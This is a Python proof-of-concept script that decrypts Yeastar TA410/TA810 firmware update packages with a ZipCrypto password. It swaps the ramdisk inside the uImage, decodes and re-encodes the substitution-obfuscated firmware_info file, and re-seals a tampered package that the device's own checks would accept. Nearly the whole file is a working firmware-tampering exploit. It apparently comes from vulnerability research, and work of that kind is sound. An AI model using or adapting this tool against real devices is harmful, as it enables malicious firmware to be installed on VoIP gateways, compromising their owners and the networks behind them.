#!/usr/bin/env python3
"""B03-20 PoC: decrypt, tamper and re-seal a Yeastar TA410/TA810 firmware update package.

Standard library only (plus e2fsprogs `debugfs` for the in-place ext2 edit).
The container layout, the ZipCrypto password, the two `firmware_info`
substitution alphabets and the MD5 checks are all taken from the device-side
binaries of this very firmware (`/bin/firmware_detect`, `/bin/ysunzip`,
`firmware_update`) - nothing here is needed that the device does not have.

  repack.py unpack <vendor.bin> <password> <outdir>   decrypt -> <outdir>/firmware.tar + <outdir>/files/
  repack.py tamper <uImage> <new.ext2 ...> <out.tar>   rebuild the uImage with a new ramdisk image
  repack.py seal   <files_dir> <password> <out.bin>   tar + ZipCrypto -> update package
  repack.py info   decode|encode <file>               firmware_info <-> clear text
  repack.py check  <package.bin> <password>           what the device-side unzip would see
"""
import hashlib
import io
import os
import struct
import subprocess
import sys
import tarfile
import zlib
from pathlib import Path

CRCTAB = []
for _n in range(256):
    _c = _n
    for _ in range(8):
        _c = (_c >> 1) ^ (0xEDB88320 if _c & 1 else 0)
    CRCTAB.append(_c)


def crc_upd(crc, c):  # PKWARE raw crc32 step (no final xor)
    return (crc >> 8) ^ CRCTAB[(crc ^ c) & 0xFF]


class ZipCrypto:
    """Traditional PKWARE encryption (the only cipher /bin/ysunzip accepts)."""

    def __init__(self, password):
        self.k = [0x12345678, 0x23456789, 0x34567890]
        for b in password.encode("latin1"):
            self._upd(b)

    def _upd(self, c):
        k = self.k
        k[0] = crc_upd(k[0], c)
        k[1] = ((k[1] + (k[0] & 0xFF)) * 134775813 + 1) & 0xFFFFFFFF
        k[2] = crc_upd(k[2], k[1] >> 24)

    def crypt(self, data, encrypt=False):
        """ZipCrypto is a stream cipher; the keys are always stepped with the PLAINTEXT byte."""
        out = bytearray(len(data))
        k = self.k
        tab = CRCTAB
        k0, k1, k2 = k
        for i, c in enumerate(data):
            t = (k2 | 2) & 0xFFFF
            p = c if encrypt else c ^ (((t * (t ^ 1)) >> 8) & 0xFF)
            if encrypt:
                out[i] = p ^ (((t * (t ^ 1)) >> 8) & 0xFF)
            k0 = (k0 >> 8) ^ tab[(k0 ^ p) & 0xFF]
            k1 = ((k1 + (k0 & 0xFF)) * 134775813 + 1) & 0xFFFFFFFF
            k2 = (k2 >> 8) ^ tab[(k2 ^ (k1 >> 24)) & 0xFF]
            if not encrypt:
                out[i] = p
        k[0], k[1], k[2] = k0, k1, k2
        return bytes(out)


def zip_decrypt(path, password):
    d = Path(path).read_bytes()
    sig, ver, flags, method, mtime, mdate, crc, csize, usize, nlen, xlen = struct.unpack(
        "<IHHHHHIIIHH", d[:30])
    assert sig == 0x04034B50, "not a zip local header"
    name = d[30:30 + nlen].decode("latin1")
    assert flags & 1, "entry is not encrypted"
    assert method == 8, f"unexpected compression method {method}"
    # crc / csize / usize are taken from the central directory (works with and without flag bit 3,
    # the data-descriptor flag that the vendor archive sets)
    eocd = d.rfind(b"PK\x05\x06")
    n_ent, cd_size, cd_off = struct.unpack("<HII", d[eocd + 10:eocd + 20])
    assert n_ent == 1, n_ent
    (csig, _vm, _vn, cflags, _cm, _ct, _cdt, crc, csize, usize, cnlen, _cx, _cc, _cd, _ci,
     _ea, lfh_off) = struct.unpack("<IHHHHHHIIIHHHHHII", d[cd_off:cd_off + 46])
    assert csig == 0x02014B50 and lfh_off == 0
    assert d[cd_off + 46:cd_off + 46 + cnlen].decode("latin1") == name
    blob = d[30 + nlen + xlen:30 + nlen + xlen + csize]
    z = ZipCrypto(password)
    hdr = z.crypt(blob[:12])
    # Info-ZIP check byte: high byte of the CRC32, or of the DOS time when flag bit 3 is set
    check = ((mtime >> 8) if flags & 8 else (crc >> 24)) & 0xFF
    if hdr[11] != check:
        raise SystemExit(f"incorrect password (check byte {hdr[11]:#04x} != {check:#04x})")
    plain = zlib.decompress(z.crypt(blob[12:]), -15)
    got = zlib.crc32(plain) & 0xFFFFFFFF
    if got != crc or len(plain) != usize:
        raise SystemExit("CRC / size mismatch after decryption")
    print(f"unzip ok: {name} {usize} bytes, crc32 {crc:08x}, "
          f"md5 {hashlib.md5(plain).hexdigest()}")
    return name, plain


def zip_encrypt(path, name, plain, password, mtime=(0x8CAE, 0x489D)):
    comp = zlib.compressobj(6, zlib.DEFLATED, -15)
    body = comp.compress(plain) + comp.flush()
    crc = zlib.crc32(plain) & 0xFFFFFFFF
    z = ZipCrypto(password)
    hdr = bytes(os.urandom(11)) + bytes([(crc >> 24) & 0xFF])
    data = z.crypt(hdr, True) + z.crypt(body, True)
    lfh = struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, 0x0001, 8, mtime[0], mtime[1], crc,
                      len(data), len(plain), len(name), 0)
    cdh = struct.pack("<IHHHHHHIIIHHHHHII", 0x02014B50, 0x031E, 20, 0x0001, 8, mtime[0],
                      mtime[1], crc, len(data), len(plain), len(name), 0, 0, 0, 0, 0o100644, 0)
    out = lfh + name.encode() + data + cdh + name.encode()
    eocd = struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, 1, 1, len(cdh) + len(name),
                       len(lfh) + len(name) + len(data), 0)
    Path(path).write_bytes(out + eocd)
    print(f"sealed {path}: {len(out + eocd)} bytes (member {name}, {len(plain)} -> "
          f"{len(data)} bytes ZipCrypto), sha256 {hashlib.sha256(out + eocd).hexdigest()}")


ALPHA_PLAIN = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789=.\n"
ALPHA_CODE = "234567819*xy+abcdefghijklmNOPQRSTUVWXYZstuvwFGHIJKLM@%^rzABCDE!n0"


def info_encode(text):
    return "".join(ALPHA_CODE[ALPHA_PLAIN.index(c)] if c in ALPHA_PLAIN else c for c in text)


def info_decode(text):
    return "".join(ALPHA_PLAIN[ALPHA_CODE.index(c)] if c in ALPHA_CODE else c for c in text)


UIMAGE_HDR = ">IIIIIIIBBBB32s"  # magic hcrc time size load ep dcrc os arch type comp name


def uimage_split(data):
    (magic, hcrc, t, size, load, ep, dcrc, os_, arch, typ, comp, name) = struct.unpack(
        UIMAGE_HDR, data[:64])
    p = data[64:64 + size]
    lens, off = [], 0
    while True:
        (v,) = struct.unpack(">I", p[off:off + 4])
        off += 4
        if v == 0:
            break
        lens.append(v)
    parts = []
    for i, L in enumerate(lens):
        if i:                      # parts are 4-byte aligned, no padding after the last one
            off += -off % 4
        parts.append(p[off:off + L])
        off += L
    assert off == len(p), (off, len(p))
    return dict(hcrc=hcrc, time=t, load=load, ep=ep, os=os_, arch=arch, type=typ, comp=comp,
                name=name, parts=parts)


def uimage_build(parts, meta):
    payload = b"".join(struct.pack(">I", L) for L in [len(x) for x in parts]) + b"\0\0\0\0"
    for x in parts:
        payload += b"\0" * (-len(payload) % 4) + x
    dcrc = zlib.crc32(payload) & 0xFFFFFFFF
    head = struct.pack(UIMAGE_HDR, 0x27051956, 0, meta["time"], len(payload), meta["load"],
                       meta["ep"], dcrc, meta["os"], meta["arch"], meta["type"], meta["comp"],
                       meta["name"])
    hcrc = zlib.crc32(head) & 0xFFFFFFFF
    return head[:4] + struct.pack(">I", hcrc) + head[8:] + payload


def make_tar(files_dir):
    buf = io.BytesIO()
    files_dir = Path(files_dir)
    top = files_dir / "firmware"          # the device expects /ramdisk1/firmware/*
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT) as tf:
        for p in [top] + sorted(top.rglob("*")):
            ti = tf.gettarinfo(str(p), arcname="firmware" if p == top else str(
                p.relative_to(files_dir)))
            ti.uid = ti.gid = 0
            ti.uname = ti.gname = "root"
            ti.mtime = 1461922633
            if p.is_dir():
                ti.mode = 0o755
                tf.addfile(ti)
            else:
                ti.mode = 0o755 if os.access(p, os.X_OK) else 0o644
                with open(p, "rb") as f:
                    tf.addfile(ti, f)
    return buf.getvalue()


def main():
    cmd, args = sys.argv[1], sys.argv[2:]
    if cmd == "unpack":
        src, password, outdir = args
        name, plain = zip_decrypt(src, password)
        od = Path(outdir)
        od.mkdir(parents=True, exist_ok=True)
        (od / "firmware.tar").write_bytes(plain)
        (od / "files").mkdir(exist_ok=True)
        with tarfile.open(fileobj=io.BytesIO(plain)) as tf:
            tf.extractall(od / "files", filter="data")
        for p in sorted((od / "files").rglob("*")):
            if p.is_file():
                print(f"  {p.stat().st_size:9d}  {p.relative_to(od / 'files')}")
    elif cmd == "tamper":
        src, new_rd, out = args[0], args[1], args[2]
        data = Path(src).read_bytes()
        ui = uimage_split(data)
        assert zlib.crc32(data[64:64 + struct.unpack('>I', data[12:16])[0]]) & 0xFFFFFFFF \
            == struct.unpack(">I", data[24:28])[0], "uImage data CRC mismatch (input)"
        kernel_gz, rd_gz = ui["parts"]
        rd_old = zlib.decompress(rd_gz, 31)
        rd_new = Path(new_rd).read_bytes()
        assert len(rd_new) == len(rd_old), "ramdisk size must be preserved"
        print(f"ramdisk: vendor md5 {hashlib.md5(rd_old).hexdigest()} -> "
              f"modified md5 {hashlib.md5(rd_new).hexdigest()} ({len(rd_new)} bytes)")
        comp = zlib.compressobj(9, zlib.DEFLATED, 31)
        rd_gz_new = comp.compress(rd_new) + comp.flush()
        out_bytes = uimage_build([kernel_gz, rd_gz_new], ui)
        Path(out).write_bytes(out_bytes)
        chk = uimage_split(out_bytes)
        print(f"uImage rebuilt: {len(out_bytes)} bytes, kernel part unchanged "
              f"({hashlib.sha256(kernel_gz).hexdigest()[:16]}...), data crc32 in header "
              f"{chk and struct.unpack('>I', out_bytes[24:28])[0]:08x}, sha256 "
              f"{hashlib.sha256(out_bytes).hexdigest()}")
    elif cmd == "seal":
        files_dir, password, out = args
        info = (Path(files_dir) / "firmware" / "firmware_info").read_bytes().decode("latin1")
        clear = info_decode(info)
        md5s = dict(l.split("=", 1) for l in clear.split("\n") if "=" in l and
                    l.split("=", 1)[0].endswith("_md5"))
        base = Path(files_dir) / "firmware"
        for k, v in md5s.items():
            f = base / k.replace("_md5", "_name")
            name = dict(l.split("=", 1) for l in clear.split("\n") if "=" in l)[
                k.replace("_md5", "_name")]
            got = hashlib.md5((base / name).read_bytes()).hexdigest()
            print(f"  firmware_info {k}={v}  actual md5({name})={got}  "
                  f"{'MATCH' if got == v else 'MISMATCH'}")
        zip_encrypt(out, "firmware.tar", make_tar(files_dir), password)
    elif cmd == "info":
        mode, f = args
        text = Path(f).read_bytes().decode("latin1")
        print(info_decode(text) if mode == "decode" else info_encode(text), end="")
    elif cmd == "check":
        src, password = args
        name, plain = zip_decrypt(src, password)
        with tarfile.open(fileobj=io.BytesIO(plain)) as tf:
            for m in tf.getmembers():
                print(f"  {m.mode:o} {m.uid}:{m.gid} {m.size:9d} {m.name}")
    else:
        raise SystemExit(__doc__)


if __name__ == "__main__":
    main()
